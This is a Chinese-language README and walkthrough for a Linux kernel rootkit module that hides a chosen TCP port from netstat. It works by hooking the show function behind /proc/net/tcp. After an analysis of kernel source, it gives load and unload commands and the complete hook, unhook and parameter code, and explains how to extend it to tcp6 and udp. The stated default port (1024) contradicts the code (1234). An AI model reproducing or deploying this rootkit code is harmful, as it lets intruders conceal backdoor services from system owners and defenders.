# 用vfs_hook的方式隐藏端口

## 功能

功能是隐藏指定的tcpv4端口，不过只要改一个地方就可以隐藏tcpv6的端口，只要改2个地方就可以隐藏udp v4或者udp v6的端口。

方法见注释：

```
const char proc_file[]= "/proc/net/tcp"; //you can change tcp to tcp6 or udp or udp6
#define AFINFO struct tcp_seq_afinfo  //use this for tcp/tcp6
//#define AFINFO struct udp_seq_afinfo  //use this for udp/udp6
```

## 使用

#### 加载hook
```
sudo insmod rootkit.ko port=22
```
注：可以用内核模块参数指定端口，如果不指定，默认为1024端口。

#### 卸载hook 
```
sudo rmmod rootkit.ko
```

## 支持的系统

在rhel7(3.10内核)和ubuntu18(4.10内核)上测试通过。

## 思路

先分析netstat的过程。用`strace netstat -nl  2>&1  1>/dev/null|grep "/proc"`命令，跟踪netstat使用的系统调用中，哪些涉及了proc文件系统

```
[wangyu@localhost ~]$ strace netstat -nl  2>&1  1>/dev/null|grep "/proc"
open("/proc/net/tcp", O_RDONLY)         = 3
open("/proc/net/tcp6", O_RDONLY)        = 3
open("/proc/net/sctp/eps", O_RDONLY)    = -1 ENOENT (No such file or directory)
open("/proc/net/sctp6/eps", O_RDONLY)   = -1 ENOENT (No such file or directory)
open("/proc/net/sctp/assocs", O_RDONLY) = -1 ENOENT (No such file or directory)
open("/proc/net/sctp6/assocs", O_RDONLY) = -1 ENOENT (No such file or directory)
open("/proc/net/udp", O_RDONLY)         = 3
open("/proc/net/udp6", O_RDONLY)        = 3
open("/proc/net/udplite", O_RDONLY)     = 3
open("/proc/net/udplite6", O_RDONLY)    = 3
open("/proc/net/raw", O_RDONLY)         = 3
open("/proc/net/raw6", O_RDONLY)        = 3
open("/proc/net/unix", O_RDONLY)        = 3
open("/proc/net/ipx/socket", O_RDONLY)  = -1 ENOENT (No such file or directory)
open("/proc/net/ipx", O_RDONLY)         = -1 ENOENT (No such file or directory)
open("/proc/net/ax25", O_RDONLY)        = -1 ENOENT (No such file or directory)
open("/proc/net/x25", O_RDONLY)         = -1 ENOENT (No such file or directory)
open("/proc/net/nr", O_RDONLY)          = -1 ENOENT (No such file or directory)
```
从上面数据大概可以猜到/proc/net/tcp这个文件是proc中负责监听端口信息的。用google查了一下确认，确实如此。

文件内容如下：
```
[wangyu@localhost ~]$ cat /proc/net/tcp
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode                                                     
   0: 00000000:006F 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 37472 1 ffff9fd88d7a8000 100 0 0 10 0                     
   1: 00000000:1770 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 48864 1 ffff9fd88ab707c0 100 0 0 10 0                     
   2: 017AA8C0:0035 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 50036 1 ffff9fd88aae8000 100 0 0 10 0                     
   3: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 48578 1 ffff9fd88ab70000 100 0 0 10 0                     
   4: 0100007F:0277 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 46785 1 ffff9fd88d7a87c0 100 0 0 10 0                     
   5: 0100007F:0019 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 47700 1 ffff9fd88e2d0000 100 0 0 10 0
```
比如其中第5行的00000000:0016 （十六进制）就是表示监听在0.0.0.0这个地址和22端口。

目前的hook思路是，用filp_open打开这个文件，获得文件对应的file_operations，hook掉其中的read, 相关结构体如下：

###### include/linux/fs.h
```
struct file {
	union {
		struct llist_node	fu_llist;
		struct rcu_head 	fu_rcuhead;
	} f_u;
	struct path		f_path;
	struct inode		*f_inode;	/* cached value */
	const struct file_operations	*f_op;
        .....
}
struct file_operations {
	struct module *owner;
	loff_t (*llseek) (struct file *, loff_t, int);
	ssize_t (*read) (struct file *, char __user *, size_t, loff_t *);
	ssize_t (*write) (struct file *, const char __user *, size_t, loff_t *);
	ssize_t (*read_iter) (struct kiocb *, struct iov_iter *);
	ssize_t (*write_iter) (struct kiocb *, struct iov_iter *);
        .....
}
```

不过这样hook比较麻烦，难以精确匹配和移除文件件中的某一行。 所以现在的思路是，看看read函数中调用的函数有没有更好的hook点。 

现在需要知道file_operation中的read指向的函数是哪个。

先阅读一下内核源码，看/proc/net/tcp这个文件是怎么注册的。关键代码如下：
###### net/ipv4/tcp_ipv4.c
```
int tcp_proc_register(struct net *net, struct tcp_seq_afinfo *afinfo)
{
	int rc = 0;
	struct proc_dir_entry *p;

	afinfo->seq_ops.start		= tcp_seq_start;
	afinfo->seq_ops.next		= tcp_seq_next;
	afinfo->seq_ops.stop		= tcp_seq_stop;

	p = proc_create_data(afinfo->name, S_IRUGO, net->proc_net,
			     afinfo->seq_fops, afinfo);
	if (!p)
		rc = -ENOMEM;
	return rc;
}
EXPORT_SYMBOL(tcp_proc_register);
```

```
static const struct file_operations tcp_afinfo_seq_fops = {
	.owner   = THIS_MODULE,
	.open    = tcp_seq_open,
	.read    = seq_read,
	.llseek  = seq_lseek,
	.release = seq_release_net
};

static struct tcp_seq_afinfo tcp4_seq_afinfo = {
	.name		= "tcp",
	.family		= AF_INET,
	.seq_fops	= &tcp_afinfo_seq_fops,
	.seq_ops	= {
		.show		= tcp4_seq_show,
	},
};

static int __net_init tcp4_proc_init_net(struct net *net)
{
	return tcp_proc_register(net, &tcp4_seq_afinfo);
}
```
###### /fs/proc/generic.c
```
struct proc_dir_entry *proc_create_data(const char *name, umode_t mode,
					struct proc_dir_entry *parent,
					const struct file_operations *proc_fops,
					void *data)
{
	struct proc_dir_entry *pde;
	if ((mode & S_IFMT) == 0)
		mode |= S_IFREG;

	if (!S_ISREG(mode)) {
		WARN_ON(1);	/* use proc_mkdir() */
		return NULL;
	}

	BUG_ON(proc_fops == NULL);

	if ((mode & S_IALLUGO) == 0)
		mode |= S_IRUGO;
	pde = __proc_create(&parent, name, mode, 1);
	if (!pde)
		goto out;
	pde->proc_fops = proc_fops;
	pde->data = data;
	pde->proc_iops = &proc_file_inode_operations;
	if (proc_register(parent, pde) < 0)
		goto out_free;
	return pde;
out_free:
	kfree(pde);
out:
	return NULL;
}
EXPORT_SYMBOL(proc_create_data);
```
所以，可以看到/proc/net/tcp是用tcp4_proc_init_net注册的，file_operations的read函数就是tcp_afinfo_seq_fops.read，也就是seq_read这个函数。

然后分析seq_read的代码，如下：
###### /fs/seq_file.c 
```
/**
 *	seq_read -	->read() method for sequential files.
 *	@file: the file to read from
 *	@buf: the buffer to read to
 *	@size: the maximum number of bytes to read
 *	@ppos: the current position in the file
 *
 *	Ready-made ->f_op->read()
 */
ssize_t seq_read(struct file *file, char __user *buf, size_t size, loff_t *ppos)
{
	struct seq_file *m = file->private_data;
	size_t copied = 0;
	loff_t pos;
	size_t n;
	void *p;
	int err = 0;

	mutex_lock(&m->lock);

	/*
	 * seq_file->op->..m_start/m_stop/m_next may do special actions
	 * or optimisations based on the file->f_version, so we want to
	 * pass the file->f_version to those methods.
	 *
	 * seq_file->version is just copy of f_version, and seq_file
	 * methods can treat it simply as file version.
	 * It is copied in first and copied out after all operations.
	 * It is convenient to have it as  part of structure to avoid the
	 * need of passing another argument to all the seq_file methods.
	 */
	m->version = file->f_version;

	/*
	 * if request is to read from zero offset, reset iterator to first
	 * record as it might have been already advanced by previous requests
	 */
	if (*ppos == 0)
		m->index = 0;

	/* Don't assume *ppos is where we left it */
	if (unlikely(*ppos != m->read_pos)) {
		while ((err = traverse(m, *ppos)) == -EAGAIN)
			;
		if (err) {
			/* With prejudice... */
			m->read_pos = 0;
			m->version = 0;
			m->index = 0;
			m->count = 0;
			goto Done;
		} else {
			m->read_pos = *ppos;
		}
	}

	/* grab buffer if we didn't have one */
	if (!m->buf) {
		m->buf = seq_buf_alloc(m->size = PAGE_SIZE);
		if (!m->buf)
			goto Enomem;
	}
	/* if not empty - flush it first */
	if (m->count) {
		n = min(m->count, size);
		err = copy_to_user(buf, m->buf + m->from, n);
		if (err)
			goto Efault;
		m->count -= n;
		m->from += n;
		size -= n;
		buf += n;
		copied += n;
		if (!m->count) {
			m->from = 0;
			m->index++;
		}
		if (!size)
			goto Done;
	}
	/* we need at least one record in buffer */
	pos = m->index;
	p = m->op->start(m, &pos);
	while (1) {
		err = PTR_ERR(p);
		if (!p || IS_ERR(p))
			break;
		err = m->op->show(m, p);
		if (err < 0)
			break;
		if (unlikely(err))
			m->count = 0;
		if (unlikely(!m->count)) {
			p = m->op->next(m, p, &pos);
			m->index = pos;
			continue;
		}
		if (m->count < m->size)
			goto Fill;
		m->op->stop(m, p);
		kvfree(m->buf);
		m->count = 0;
		m->buf = seq_buf_alloc(m->size <<= 1);
		if (!m->buf)
			goto Enomem;
		m->version = 0;
		pos = m->index;
		p = m->op->start(m, &pos);
	}
	m->op->stop(m, p);
	m->count = 0;
	goto Done;
Fill:
	/* they want more? let's try to get some more */
	while (m->count < size) {
		size_t offs = m->count;
		loff_t next = pos;
		p = m->op->next(m, p, &next);
		if (!p || IS_ERR(p)) {
			err = PTR_ERR(p);
			break;
		}
		err = m->op->show(m, p);
		if (seq_has_overflowed(m) || err) {
			m->count = offs;
			if (likely(err <= 0))
				break;
		}
		pos = next;
	}
	m->op->stop(m, p);
	n = min(m->count, size);
	err = copy_to_user(buf, m->buf, n);
	if (err)
		goto Efault;
	copied += n;
	m->count -= n;
	if (m->count)
		m->from = n;
	else
		pos++;
	m->index = pos;
Done:
	if (!copied)
		copied = err;
	else {
		*ppos += copied;
		m->read_pos += copied;
	}
	file->f_version = m->version;
	mutex_unlock(&m->lock);
	return copied;
Enomem:
	err = -ENOMEM;
	goto Done;
Efault:
	err = -EFAULT;
	goto Done;
}
```
其中负责显示文件中每一行的代码是m->op->show(m, p)，其中m是 `struct seq_file *m = file->private_data`。

前面说的hook调整个read方法相当于hook在每次read调用上，hook在m->op->show相当于hook在文件的每一行上。hook在m->op->show上更简单直接，所以现在思路改为hook m->op->show。

从前面代码可以看到seq_file是从file->private_data这个void*指针转换而来的，为了hook掉m->op->show，现在需要看一下file->private_data是在哪里填的。

根据设备驱动课上学的知识，这个一般是在file_operations.open里面填的：
```
static const struct file_operations tcp_afinfo_seq_fops = {
	.owner   = THIS_MODULE,
	.open    = tcp_seq_open,
	.read    = seq_read,
	.llseek  = seq_lseek,
	.release = seq_release_net
};
```
(上面代码前面有贴过，再贴一次)

可以看到 open指向tcp_seq_open，下面看和tcp_seq_open这个函数相关的几个函数的代码：
```
int seq_open_net(struct inode *ino, struct file *f,
		 const struct seq_operations *ops, int size)
{
	struct net *net;
	struct seq_net_private *p;

	BUG_ON(size < sizeof(*p));

	net = get_proc_net(ino);
	if (net == NULL)
		return -ENXIO;

	p = __seq_open_private(f, ops, size);
	if (p == NULL) {
		put_net(net);
		return -ENOMEM;
	}
#ifdef CONFIG_NET_NS
	p->net = net;
#endif
	return 0;
}
EXPORT_SYMBOL_GPL(seq_open_net);
```
```
void *__seq_open_private(struct file *f, const struct seq_operations *ops,
		int psize)
{
	int rc;
	void *private;
	struct seq_file *seq;

	private = kzalloc(psize, GFP_KERNEL);
	if (private == NULL)
		goto out;

	rc = seq_open(f, ops);
	if (rc < 0)
		goto out_free;

	seq = f->private_data;
	seq->private = private;
	return private;

out_free:
	kfree(private);
out:
	return NULL;
}
EXPORT_SYMBOL(__seq_open_private);
```
```
/**
 *	seq_open -	initialize sequential file
 *	@file: file we initialize
 *	@op: method table describing the sequence
 *
 *	seq_open() sets @file, associating it with a sequence described
 *	by @op.  @op->start() sets the iterator up and returns the first
 *	element of sequence. @op->stop() shuts it down.  @op->next()
 *	returns the next element of sequence.  @op->show() prints element
 *	into the buffer.  In case of error ->start() and ->next() return
 *	ERR_PTR(error).  In the end of sequence they return %NULL. ->show()
 *	returns 0 in case of success and negative number in case of error.
 *	Returning SEQ_SKIP means "discard this element and move on".
 *	Note: seq_open() will allocate a struct seq_file and store its
 *	pointer in @file->private_data. This pointer should not be modified.
 */
int seq_open(struct file *file, const struct seq_operations *op)
{
	struct seq_file *p;

	WARN_ON(file->private_data);

	p = kzalloc(sizeof(*p), GFP_KERNEL);
	if (!p)
		return -ENOMEM;

	file->private_data = p;

	mutex_init(&p->lock);
	p->op = op;

	// No refcounting: the lifetime of 'p' is constrained
	// to the lifetime of the file.
	p->file = file;

	/*
	 * Wrappers around seq_open(e.g. swaps_open) need to be
	 * aware of this. If they set f_version themselves, they
	 * should call seq_open first and then set f_version.
	 */
	file->f_version = 0;

	/*
	 * seq_files support lseek() and pread().  They do not implement
	 * write() at all, but we clear FMODE_PWRITE here for historical
	 * reasons.
	 *
	 * If a client of seq_files a) implements file.write() and b) wishes to
	 * support pwrite() then that client will need to implement its own
	 * file.open() which calls seq_open() and then sets FMODE_PWRITE.
	 */
	file->f_mode &= ~FMODE_PWRITE;
	return 0;
}
EXPORT_SYMBOL(seq_open);
```
```
int tcp_seq_open(struct inode *inode, struct file *file)
{
	struct tcp_seq_afinfo *afinfo = PDE_DATA(inode);
	struct tcp_iter_state *s;
	int err;

	err = seq_open_net(inode, file, &afinfo->seq_ops,
			  sizeof(struct tcp_iter_state));
	if (err < 0)
		return err;

	s = ((struct seq_file *)file->private_data)->private;
	s->family		= afinfo->family;
	s->last_pos		= 0;
	return 0;
}
EXPORT_SYMBOL(tcp_seq_open);
```
tcp_seq_open函数中调用了seq_open_net，seq_open_net中调用了seq_open_net，seq_open_net中调用了__seq_open_private,后者又调用了seq_open。

而前面提到的seq_file结构体正是在seq_open里面kzalloc分配，并赋值给file->private_data的。 而seq_file结构体的op (前面的m->op)是由tcp_seq_open通过`struct tcp_seq_afinfo *afinfo = PDE_DATA(inode);`获得tcp_seq_afinfo，再通过`seq_open_net(inode, file, &afinfo->seq_ops,sizeof(struct tcp_iter_state)); `传给seq_open_net最终传给seq_open，并赋值的。  

所以，想要hook前面说的m->op->show，只要hook PDE_DATA(inode)->seq_ops->show就可以了。

至于PDE_DATA是什么，相关代码如下：

###### fs/proc/generic.c
```
void *PDE_DATA(const struct inode *inode)
{
	return __PDE_DATA(inode);
}
EXPORT_SYMBOL(PDE_DATA);
```
###### fs/proc/internal.h
```
struct proc_dir_entry {
	unsigned int low_ino;
	umode_t mode;
	nlink_t nlink;
	kuid_t uid;
	kgid_t gid;
	loff_t size;
	const struct inode_operations *proc_iops;
	const struct file_operations *proc_fops;
	struct proc_dir_entry *parent;
	struct rb_root subdir;
	struct rb_node subdir_node;
	void *data;
	atomic_t count;		/* use count */
	atomic_t in_use;	/* number of callers into module in progress; */
			/* negative -> it's going away RSN */
	struct completion *pde_unload_completion;
	struct list_head pde_openers;	/* who did ->open, but not ->release */
	spinlock_t pde_unload_lock; /* proc_fops checks and pde_users bumps */
	u8 namelen;
	char name[];
};

union proc_op {
	int (*proc_get_link)(struct dentry *, struct path *);
	int (*proc_show)(struct seq_file *m,
		struct pid_namespace *ns, struct pid *pid,
		struct task_struct *task);
};

struct proc_inode {
	struct pid *pid;
	unsigned int fd;
	union proc_op op;
	struct proc_dir_entry *pde;
	struct ctl_table_header *sysctl;
	struct ctl_table *sysctl_entry;
	const struct proc_ns_operations *ns_ops;
	struct inode vfs_inode;
};

/*
 * General functions
 */
static inline struct proc_inode *PROC_I(const struct inode *inode)
{
	return container_of(inode, struct proc_inode, vfs_inode);
}

static inline struct proc_dir_entry *PDE(const struct inode *inode)
{
	return PROC_I(inode)->pde;
}

static inline void *__PDE_DATA(const struct inode *inode)
{
	return PDE(inode)->data;
}
```
简单来说，PDE_DATA用container_of从inode获得proc_inode, 然后返回proc_inode->pde->data这个void指针。

现在还有一个问题是怎么获得inode, 相关结构体如下：

###### include/linux/fs.h
```
struct file {
	union {
		struct llist_node	fu_llist;
		struct rcu_head 	fu_rcuhead;
	} f_u;
	struct path		f_path;
	struct inode		*f_inode;	/* cached value */
	const struct file_operations	*f_op;
        .....
}
```
###### include/linux/path.h

```
struct path {
	struct vfsmount *mnt;
	struct dentry *dentry;
};
```
###### include/linux/dcache.h
```
struct dentry {
	/* RCU lookup touched fields */
	unsigned int d_flags;		/* protected by d_lock */
	seqcount_t d_seq;		/* per dentry seqlock */
	struct hlist_bl_node d_hash;	/* lookup hash list */
	struct dentry *d_parent;	/* parent directory */
	struct qstr d_name;
	struct inode *d_inode;		/* Where the name belongs to - NULL is
					 * negative */
	unsigned char d_iname[DNAME_INLINE_LEN];	/* small names */

	/* Ref lookup also touches following */
	struct lockref d_lockref;	/* per-dentry lock and refcount */
	const struct dentry_operations *d_op;
	struct super_block *d_sb;	/* The root of the dentry tree */
	unsigned long d_time;		/* used by d_revalidate */
	void *d_fsdata;			/* fs-specific data */

	union {
		struct list_head d_lru;		/* LRU list */
		wait_queue_head_t *d_wait;	/* in-lookup ones only */
	};
	struct list_head d_child;	/* child of parent list */
	struct list_head d_subdirs;	/* our children */
	/*
	 * d_alias and d_rcu can share memory
	 */
	union {
		struct hlist_node d_alias;	/* inode alias list */
		struct hlist_bl_node d_in_lookup_hash;	/* only for in-lookup ones */
	 	struct rcu_head d_rcu;
	} d_u;
};
```

可以看到从filp->f_path.dentry->d_inode可以获得inode。 

（另外，注意file结构体里面直接就有个inode指针(filp->inode)，经测试直接hook filp->inode也可以成功， 但是注释里说filp->inode是cached value，不知道是不是意味着这个值可能不够新？或者有时直接就是空？稳妥起见还是用filp->f_path.dentry->d_inode吧） 

## 代码分析 

最终hook代码如下：

```
static int lkm_init(void){
        struct file *filp;
        AFINFO *afinfo;

        filp = filp_open(proc_file,O_RDONLY, 0);
        if(IS_ERR(filp)){
                printk("vfs hook failed\n");
        }
        else{
                printk("vfs hook succ\n");
                afinfo = PDE_DATA(filp->f_path.dentry->d_inode);
                real_seq_show = afinfo->seq_ops.show;
                p_seq_show=&afinfo->seq_ops.show;
                afinfo->seq_ops.show = hacked_seq_show;
                filp_close(filp, 0);
        }
    return 0;
}

```
过程：1.filp_open打开文件 2.从filp->f_path.dentry->d_inode 获得inode，从inode用PDE_DATA宏获得afinfo 3.把afinfo->seq_ops.show hook成自己的hacked_seq_show,hook前记住原来的afinfo->seq_ops.show（保存为real_seq_show）。

hacked_seq_show函数如下：
```
int hacked_seq_show(struct seq_file *seq, void *v){
	int ret;
	char buf[10];
	int count_before,count_after;
	snprintf(buf, sizeof(buf), ":%04X", port);
	count_before=seq->count;
	ret = real_seq_show(seq, v);
	count_after=seq->count;
	//printk("count=%d\n",(int)seq->count);
	if(strnstr(seq->buf + count_before, buf, count_after-count_before)){
		seq->count = count_before;
	}
	return ret;
}
```
主要思路：1.调用real_seq_show 2.记录下调用real_seq_show前的buffer大小count_before，和调用后的buffer大小count_after。 3. 用strnstr在real_seq_show刚才填的字符串中查找要掩藏的端口（%04X格式，前面加个冒号），如果找到了就把刚才填的东西整个删掉。

卸载的代码：
```
static void lkm_exit(void){
	if(real_seq_show&&p_seq_show){
		*p_seq_show=real_seq_show;
		printk("hook removed\n");
	}
	else{
		printk("nothing to do\n");
	}
	return;
}
```
只要在hook时记录还原时候要用到的内存地址p_seq_show，在卸载时直接把它改回real_seq_show就可以了。

内核模块参数：
```
int port=1234;
module_param(port, int, 0644);
```
用module_param宏即可。

## 更多相关的内核代码整理

https://github.com/wangyu-/info_sec/wiki/vfs_rootkit

## 在线查看全部内核代码的网站

https://elixir.bootlin.com/linux/v4.10.17/source/